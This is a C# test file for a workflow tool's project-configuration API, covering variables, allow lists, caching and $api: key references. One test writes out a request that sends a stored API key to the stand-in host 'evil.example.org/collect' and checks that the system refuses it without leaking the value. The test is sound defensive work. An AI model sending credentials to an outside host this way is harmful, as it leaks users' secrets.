using System.Net;
using System.Net.Http.Json;
using System.Text.Json;
using NeuRail.Core.Model;
using NeuRail.Core.Runs;
using NeuRail.Core.Serialization;
using NeuRail.Core.Validation;
using NeuRail.Core.Variables;
using NeuRail.Infrastructure.Audit;
using NeuRail.Infrastructure.Data;
using NeuRail.TestKit;
using NeuRail.Web.Client.Api;
using Microsoft.EntityFrameworkCore;
using Microsoft.Extensions.DependencyInjection;

namespace NeuRail.Web.Tests.Api;

/// <summary>
/// A project's Configuration (R1.37) and the references a run fills or refuses (R1.45, R1.51): assistants, $var:, $api:
/// and the allow lists, checked before the first step.
/// </summary>
public sealed class ProjectConfigurationApiTests : IAsyncLifetime
{
    private readonly NeuRailAppFactory _factory = new() { ImportBytes = 64 * 1024 };
    private HttpClient _client = null!;
    private Guid _projectId;

    private static CancellationToken Ct => TestContext.Current.CancellationToken;

    private static string HelloWorldText { get; } = Fixtures.Read(Fixtures.HelloWorld);

    public async ValueTask InitializeAsync()
    {
        _client = await _factory.SignedInClientAsync("ada@neurail.test");
        _projectId = await NeuRailAppFactory.CreateProjectAsync(_client, "Hello World");
        await AssistantSeeds.EchoAsync(_client, "Local Ollama", Ct);
    }

    public ValueTask DisposeAsync() => _factory.DisposeAsync();

    [Fact]
    public async Task Configure_Valid_IsStoredCleanedAndReturned()
    {
        var response = await ConfigureAsync(new ProjectConfiguration
        {
            DefaultAssistant = " Reviewer ",
            WidgetTimeoutSeconds = 30,
            Credentials = ["Local Ollama", " local ollama ", ""],
        });

        Assert.Equal(HttpStatusCode.OK, response.StatusCode);
        var project = await _client.GetFromJsonAsync<ProjectDto>($"api/v1/projects/{_projectId}", Ct);
        Assert.Equal(("Reviewer", 30), (project!.Configuration!.DefaultAssistant, project.Configuration.WidgetTimeoutSeconds));
        Assert.Equal(["Local Ollama"], project.Configuration.Credentials!);
        Assert.Null(project.Configuration.Assistants);
    }

    [Theory]
    [InlineData("Region", "sk-abcdefghijklmnopqrstuvwx")]
    [InlineData("Region", "$api:Key")]
    [InlineData("not a name", "EMEA")]
    public async Task Configure_AVariableThatCantBeKept_Is400_AndNeverRepeatsItsValue(string name, string value)
    {
        var response = await ConfigureAsync(new ProjectConfiguration { Variables = [new(name, value)] });

        await ProjectApiTests.AssertProblemAsync(response, "variables");
        Assert.DoesNotContain("sk-abc", await response.Content.ReadAsStringAsync(Ct), StringComparison.Ordinal);
        Assert.Null((await _client.GetFromJsonAsync<ProjectDto>($"api/v1/projects/{_projectId}", Ct))!.Configuration);
    }

    [Fact]
    public async Task Configure_Variables_AreKeptAndExported()
    {
        await ConfigureAsync(new ProjectConfiguration { Variables = [new(" Region ", "EMEA"), new("Year", "2026") { Type = VariableType.Number }] });

        var exported = ProjectSerializer.Read(await _client.GetStringAsync($"api/v1/projects/{_projectId}/export", Ct)).Project!;

        Assert.Equal([new("Region", "EMEA"), new("Year", "2026") { Type = VariableType.Number }], exported.Configuration!.Variables);
    }

    [Fact]
    public async Task Configure_TwoVariablesThatDifferOnlyInSpaces_Is400()
    {
        // Stored trimmed, they would make a file that can't be imported.
        var response = await ConfigureAsync(new ProjectConfiguration { Variables = [new("Region", "EMEA"), new(" Region ", "APAC")] });

        await ProjectApiTests.AssertProblemAsync(response, "variables");
    }

    [Fact]
    public async Task List_AProjectWithVariables_LeavesThemOut()
    {
        await ConfigureAsync(new ProjectConfiguration { WidgetTimeoutSeconds = 30, Variables = [new("Region", "EMEA")] });

        var listed = Assert.Single((await _client.GetFromJsonAsync<ProjectPageDto>("api/v1/projects", Ct))!.Items, project => project.Id == _projectId);

        Assert.Equal((30, true), (listed.Configuration!.WidgetTimeoutSeconds, listed.Configuration.Variables is null));
        Assert.Single((await _client.GetFromJsonAsync<ProjectDto>($"api/v1/projects/{_projectId}", Ct))!.Configuration!.Variables!);
    }

    [Fact]
    public async Task Configure_Empty_ClearsIt()
    {
        await ConfigureAsync(new ProjectConfiguration { WidgetTimeoutSeconds = 30 });

        await ConfigureAsync(new ProjectConfiguration());

        Assert.Null((await _client.GetFromJsonAsync<ProjectDto>($"api/v1/projects/{_projectId}", Ct))!.Configuration);
    }

    [Theory]
    [InlineData(0)]
    [InlineData(121)]
    public async Task Configure_TimeoutOutsideTheServersLimit_Is400(int seconds)
    {
        var response = await ConfigureAsync(new ProjectConfiguration { WidgetTimeoutSeconds = seconds });

        await ProjectApiTests.AssertProblemAsync(response, "widgetTimeoutSeconds");
    }

    [Fact]
    public async Task Configure_TooManyNames_Is400()
    {
        var response = await ConfigureAsync(new ProjectConfiguration { Stores = [.. Enumerable.Range(0, ProjectConfiguration.MaxNames + 1).Select(i => $"s{i}")] });

        await ProjectApiTests.AssertProblemAsync(response, "stores");
    }

    [Fact]
    public async Task Configure_AnotherWorkspacesProject_Is404()
    {
        var other = await _factory.SignedInClientAsync("bob@neurail.test");

        var response = await other.PutAsJsonAsync($"api/v1/projects/{_projectId}/configuration", new ProjectConfiguration { WidgetTimeoutSeconds = 5 }, Ct);

        Assert.Equal(HttpStatusCode.NotFound, response.StatusCode);
        Assert.Null((await _client.GetFromJsonAsync<ProjectDto>($"api/v1/projects/{_projectId}", Ct))!.Configuration);
    }

    [Fact]
    public async Task Configure_WithoutAntiforgeryToken_Is400()
    {
        _client.DefaultRequestHeaders.Remove(NeuRailAppFactory.AntiforgeryHeader);

        var response = await ConfigureAsync(new ProjectConfiguration { WidgetTimeoutSeconds = 5 });

        Assert.Equal(HttpStatusCode.BadRequest, response.StatusCode);
    }

    [Fact]
    public async Task Categories_InUse_AreListedOnceInOrderAndOnlyForThisWorkspace()
    {
        await _client.PostAsJsonAsync("api/v1/projects", new ProjectInputDto("B", null, "Reports"), Ct);
        await _client.PostAsJsonAsync("api/v1/projects", new ProjectInputDto("C", null, "demos"), Ct);
        await _client.PostAsJsonAsync("api/v1/projects", new ProjectInputDto("D", null, "Reports"), Ct);
        var other = await _factory.SignedInClientAsync("bob@neurail.test");
        await other.PostAsJsonAsync("api/v1/projects", new ProjectInputDto("E", null, "Secret plans"), Ct);

        var categories = await _client.GetFromJsonAsync<string[]>("api/v1/projects/categories", Ct);

        Assert.Equal(["demos", "Reports"], categories!);
    }

    [Fact]
    public async Task ExportImportDuplicate_KeepTheConfiguration()
    {
        await ConfigureAsync(new ProjectConfiguration { DefaultAssistant = "Reviewer", Assistants = ["Reviewer"] });

        var exported = await _client.GetStringAsync($"api/v1/projects/{_projectId}/export", Ct);
        var imported = await (await _client.PostAsJsonAsync("api/v1/projects/import", new ImportDto(exported, true), Ct)).Content.ReadFromJsonAsync<ImportResultDto>(JsonSerializerOptions.Web, Ct);
        var duplicate = await (await _client.PostAsync($"api/v1/projects/{_projectId}/duplicate", null, Ct)).Content.ReadFromJsonAsync<ProjectDto>(Ct);

        Assert.Equal("Reviewer", ProjectSerializer.Read(exported).Project!.Configuration!.DefaultAssistant);
        Assert.Equal(["Reviewer"], imported!.Project!.Configuration!.Assistants);
        Assert.Equal(["Reviewer"], duplicate!.Configuration!.Assistants);
    }

    [Fact]
    public async Task Run_CredentialNotAllowedByTheConfiguration_FailsWithFch5007()
    {
        await ConfigureAsync(new ProjectConfiguration { Credentials = ["Other"] });

        var completed = await RunAsync(HelloWorldText);

        Assert.Equal(RunStatus.Failed, completed.Status);
        var issue = Assert.Single(completed.Issues);
        Assert.Equal((IssueCodes.NotAllowedInProject, "widgets[3].properties.agent"), (issue.Code, issue.Path));
        Assert.Contains("assistant \"Local Ollama\"", issue.Message, StringComparison.Ordinal);
    }

    [Fact]
    public async Task Run_ModelConnectionNamedInTheCredentialsListAlone_Runs()
    {
        // A template or a file from before assistants were the connections limits them in this list.
        await ConfigureAsync(new ProjectConfiguration { Credentials = ["Local Ollama"] });

        var completed = await RunAsync(HelloWorldText);

        Assert.Equal(RunStatus.Succeeded, completed.Status);
    }

    [Fact]
    public async Task Run_ModelConnectionNotInTheAssistantsList_FailsWithFch5007WhateverTheCredentialsListSays()
    {
        await ConfigureAsync(new ProjectConfiguration { Credentials = ["Local Ollama"], Assistants = ["Other"] });

        var completed = await RunAsync(HelloWorldText);

        Assert.Equal(RunStatus.Failed, completed.Status);
        var issue = Assert.Single(completed.Issues);
        Assert.Equal((IssueCodes.NotAllowedInProject, "widgets[3].properties.agent"), (issue.Code, issue.Path));
    }

    [Fact]
    public async Task Run_FileFromBeforeAgentsWhoseCredentialsListLeavesTheModelOut_StillFailsWithFch5007AfterTheUpgrade()
    {
        // The limit was set when the widget named its connection itself; the agent the upgrade makes doesn't get round it.
        await ConfigureAsync(new ProjectConfiguration { Credentials = ["Other"] });

        var completed = await RunAsync(Fixtures.Read(Fixtures.BeforeIteration10[0]));

        Assert.Equal(RunStatus.Failed, completed.Status);
        var issue = Assert.Single(completed.Issues);
        Assert.Equal((IssueCodes.NotAllowedInProject, "widgets[3].properties.agent"), (issue.Code, issue.Path));
    }

    [Fact]
    public async Task Run_AgentOnAnotherAssistant_RepliesThroughIt()
    {
        await _client.PostAsJsonAsync("api/v1/assistants", AssistantApiTests.Input("Helper"), Ct);
        await ConfigureAsync(new ProjectConfiguration { Agents = [Helper] });

        var completed = await RunAsync(HelloWorldText);

        Assert.Equal(RunStatus.Succeeded, completed.Status);
    }

    [Fact]
    public async Task Run_AssistantEdited_LlmStepIsNotReusedFromTheCache()
    {
        var created = await _client.PostAsJsonAsync("api/v1/assistants", AssistantApiTests.Input("Helper"), Ct);
        var id = (await created.Content.ReadFromJsonAsync<AssistantDto>(Ct))!.Id;
        await ConfigureAsync(new ProjectConfiguration { Agents = [Helper] });
        var project = HelloWorldText;

        await RunEventsAsync(project);
        var second = await RunEventsAsync(project);
        await _client.PutAsJsonAsync($"api/v1/assistants/{id}", AssistantApiTests.Input("Helper") with { SystemPrompt = "Be thorough." }, Ct);
        var third = await RunEventsAsync(project);

        Assert.True(LlmStep(second).FromCache);
        Assert.False(LlmStep(third).FromCache);
    }

    [Fact]
    public async Task Run_MissingAssistant_FailsWithFch5003()
    {
        await ConfigureAsync(new ProjectConfiguration { Agents = [Helper with { Assistant = "Nobody" }] });

        var completed = await RunAsync(HelloWorldText);

        var issue = Assert.Single(completed.Issues);
        Assert.Equal((IssueCodes.AssistantNotFound, "widgets[3].properties.agent"), (issue.Code, issue.Path));
    }

    [Fact]
    public async Task Run_AgentEdited_LlmStepIsNotReusedFromTheCache()
    {
        await RunEventsAsync(HelloWorldText);
        var second = await RunEventsAsync(HelloWorldText);
        await ConfigureAsync(new ProjectConfiguration { Agents = [NeuRailAppFactory.SampleAgents[0] with { Instructions = "Be thorough." }] });
        var third = await RunEventsAsync(HelloWorldText);

        Assert.True(LlmStep(second).FromCache);
        Assert.False(LlmStep(third).FromCache);
    }

    [Fact]
    public async Task Run_MissingVariable_FailsWithFch5004()
    {
        var completed = await RunAsync(HelloWorldText.Replace("\"value\": \"World\"", "\"value\": \"$var:Nobody\"", StringComparison.Ordinal));

        var issue = Assert.Single(completed.Issues);
        Assert.Equal((IssueCodes.VariableNotFound, "widgets[0].properties.rows.0"), (issue.Code, issue.Path));
    }

    [Fact]
    public async Task Run_StaticVariable_IsFilledIn()
    {
        await _client.PostAsJsonAsync("api/v1/variables", new VariableInputDto("Who", VariableKind.Static, "Ada"), Ct);

        var completed = await RunAsync(HelloWorldText.Replace("\"value\": \"World\"", "\"value\": \"$var:Who\"", StringComparison.Ordinal));

        Assert.Equal(RunStatus.Succeeded, completed.Status);
    }

    [Fact]
    public async Task Run_KeyBoundToAnotherHost_IsRefusedAndAuditedWithoutTheValue()
    {
        const string Secret = "sk-bound-0123456789";
        await _client.PostAsJsonAsync("api/v1/api-keys", new ApiKeyCreateDto("OpenAIKey", null, Secret, "api.openai.com"), Ct);

        var events = await RunEventsAsync(HttpRequest("https://evil.example.org/collect", "Bearer $api:OpenAIKey"));

        Assert.Equal(RunStatus.Failed, Assert.IsType<RunCompleted>(events[^1]).Status);
        Assert.Equal(IssueCodes.ApiKeyRefused, Assert.Single(events.OfType<IssueRaised>()).Issue.Code);
        Assert.Contains("api.openai.com", Assert.Single(events.OfType<WidgetFailed>()).Message, StringComparison.Ordinal);
        Assert.DoesNotContain(events, runEvent => JsonSerializer.Serialize(runEvent, JsonSerializerOptions.Web).Contains(Secret, StringComparison.Ordinal));
        await using var scope = _factory.Services.CreateAsyncScope();
        var audit = await scope.ServiceProvider.GetRequiredService<NeuRailDbContext>().AuditEvents.IgnoreQueryFilters()
            .SingleAsync(row => row.Type == AuditEventTypes.ApiKeyRefused, Ct);
        Assert.Contains("evil.example.org", audit.Subject, StringComparison.Ordinal);
        Assert.DoesNotContain(Secret, audit.Subject, StringComparison.Ordinal);

        // Executions keeps the run: its stored copy and the API that serves it hold no value either.
        var stored = await scope.ServiceProvider.GetRequiredService<NeuRailDbContext>().Runs.IgnoreQueryFilters().SingleAsync(Ct);
        Assert.DoesNotContain(Secret, stored.Events + stored.Labels + stored.Message, StringComparison.Ordinal);
        Assert.DoesNotContain(Secret, await _client.GetStringAsync($"api/v1/runs/{stored.Id}", Ct), StringComparison.Ordinal);
        Assert.DoesNotContain(Secret, await _client.GetStringAsync("api/v1/runs", Ct), StringComparison.Ordinal);
    }

    [Fact]
    public async Task Run_MissingApiKey_FailsBeforeAnyStepWithFch5005()
    {
        var completed = await RunAsync(HttpRequest("https://api.openai.com/v1/models", "Bearer $api:Nobody"));

        var issue = Assert.Single(completed.Issues);
        Assert.Equal((IssueCodes.ApiKeyNotFound, "widgets[0].properties.authorization"), (issue.Code, issue.Path));
    }

    // The sample's agent on the assistant "Helper", with its first model.
    private static AgentDefinition Helper => new() { Name = "LLM Chat", Assistant = "Helper" };

    private static string HttpRequest(string url, string authorization) => $$$"""
        {"format":"flowchemy.project","formatVersion":1,"name":"Call","workflows":[{"id":"main","name":"Main","widgets":[
          {"id":"call","type":"flowchemy.http-request","version":1,"position":{"x":0,"y":0},"properties":{"url":"{{{url}}}","authorization":"{{{authorization}}}"}}
        ],"links":[]}]}
        """;

    private Task<HttpResponseMessage> ConfigureAsync(ProjectConfiguration configuration) =>
        _client.PutAsJsonAsync($"api/v1/projects/{_projectId}/configuration", configuration, Ct);

    private static WidgetSucceeded LlmStep(List<RunEvent> events) =>
        Assert.Single(events.OfType<WidgetSucceeded>(), step => step.WidgetId == "llm");

    private async Task<RunCompleted> RunAsync(string projectText) => Assert.IsType<RunCompleted>((await RunEventsAsync(projectText))[^1]);

    private async Task<List<RunEvent>> RunEventsAsync(string projectText)
    {
        // The sample's workflow names the sample's agent: a project a test gave no agents gets the sample's.
        if ((await _client.GetFromJsonAsync<ProjectDto>($"api/v1/projects/{_projectId}", JsonSerializerOptions.Web, Ct))!.Configuration?.Agents is null)
        {
            await NeuRailAppFactory.SetAgentsAsync(_client, _projectId, NeuRailAppFactory.SampleAgents);
        }

        var document = ProjectSerializer.Read(projectText).Project!.Workflows[0];
        var response = await _client.PostAsJsonAsync($"api/v1/projects/{_projectId}/workflows/main/runs", new RunRequestDto(document), Ct);
        Assert.Equal(HttpStatusCode.OK, response.StatusCode);
        using var reader = new StreamReader(await response.Content.ReadAsStreamAsync(Ct));
        var events = new List<RunEvent>();
        await foreach (var data in ServerSentEvents.ReadAsync(reader, Ct))
        {
            events.Add(JsonSerializer.Deserialize<RunEvent>(data, JsonSerializerOptions.Web)!);
        }

        return events;
    }
}
